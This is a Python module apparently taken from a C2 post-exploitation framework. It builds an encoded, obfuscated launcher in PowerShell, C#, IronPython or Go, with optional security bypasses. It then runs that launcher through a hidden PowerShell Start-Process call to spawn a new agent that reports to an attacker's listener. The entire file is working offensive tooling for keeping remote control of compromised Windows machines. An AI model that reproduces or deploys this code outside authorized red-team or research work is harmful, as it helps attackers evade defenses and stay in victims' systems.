from simaptic.server.core.exceptions import ModuleValidationException
from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        main_menu = context.main_menu
        params = context.params
        obfuscate = context.obfuscate
        listener_name = params["Listener"]
        user_agent = params["UserAgent"]
        proxy = params["Proxy"]
        proxy_creds = params["ProxyCreds"]
        sys_wow64 = params["SysWow64"]
        language = params["Language"]

        launcher_obfuscate = params["Obfuscate"]
        launcher_obfuscate_command = params["ObfuscateCommand"]

        if language == "powershell":
            launcher = main_menu.stagergenv2.generate_launcher(
                listener_name=listener_name,
                language=language,
                encode=True,
                obfuscate=launcher_obfuscate,
                obfuscation_command=launcher_obfuscate_command,
                user_agent=user_agent,
                proxy=proxy,
                proxy_creds=proxy_creds,
                bypasses=params["Bypasses"],
            )
        elif language in ["csharp", "ironpython"]:
            launcher = main_menu.stagergenv2.generate_exe_oneliner(
                language=language,
                obfuscate=obfuscate,
                obfuscation_command=launcher_obfuscate,
                encode=True,
                listener_name=listener_name,
            )

        elif language == "go":
            launcher = main_menu.stagergenv2.generate_go_exe_oneliner(
                language=language,
                obfuscate=obfuscate,
                obfuscation_command=launcher_obfuscate,
                encode=True,
                listener_name=listener_name,
            )

        if launcher == "":
            raise ModuleValidationException("Error in launcher command generation.")

        if sys_wow64:
            stager_code = (
                "$Env:SystemRoot\\SysWow64\\WindowsPowershell\\v1.0\\" + launcher
            )
        else:
            stager_code = (
                "$Env:SystemRoot\\System32\\WindowsPowershell\\v1.0\\" + launcher
            )

        parts = stager_code.split(" ")

        script = "Start-Process -NoNewWindow -FilePath \"{}\" -ArgumentList '{}'; 'Agent spawned to {}'".format(
            parts[0], " ".join(parts[1:]), listener_name
        )

        return context.finish_inline(script)
